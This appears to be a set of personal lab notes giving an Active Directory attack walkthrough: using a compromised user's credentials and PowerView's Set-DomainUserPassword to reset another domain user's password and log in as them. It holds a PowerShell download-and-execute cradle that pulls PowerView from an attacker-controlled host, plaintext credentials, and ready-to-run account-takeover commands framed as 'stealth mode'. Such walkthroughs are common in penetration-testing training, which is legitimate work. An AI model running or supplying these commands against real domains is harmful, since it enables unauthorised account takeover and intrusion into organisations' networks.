## 🎯 Goal:

Reset `ROBERT@CORP.COM`’s password using `Set-DomainUserPassword` (via PowerView), so you can login as them.

---

## 🧰 What You Need:

- Already have `PowerView.ps1` on the target machine? If not, upload it.
    
- Have Stephanie’s creds (`stephanie / LegmanTeamBenzoin!!`)
    
- A PowerShell session on the domain-joined machine (already running or via RDP/winrm/etc.)
    

---

## 🔐 PowerShell Attack Chain (No `net.exe`, Stealth Mode)

### 🔹 1. Import PowerView

powershell

CopyEdit

`IEX (New-Object Net.WebClient).DownloadString("http://<your-ip>:8000/PowerView.ps1")`

Or if already uploaded:

powershell

CopyEdit

`. .\PowerView.ps1`

---

### 🔹 2. Set up `STEPHANIE@CORP.COM` credentials in memory

```powershell
$SecPassword = ConvertTo-SecureString 'LegmanTeamBenzoin!!' -AsPlainText -Force $Cred = New-Object System.Management.Automation.PSCredential('CORP\stephanie', $SecPassword)
```


---

### 🔹 3. Set new password for `ROBERT`

```powershell
$UserPassword = ConvertTo-SecureString 'Summer2025!' -AsPlainText -Force Set-DomainUserPassword -Identity 'robert' -AccountPassword $UserPassword -Credential $Cred
```


✅ That’s it! If successful, you can now authenticate as `robert@corp.com` using `Summer2025!`.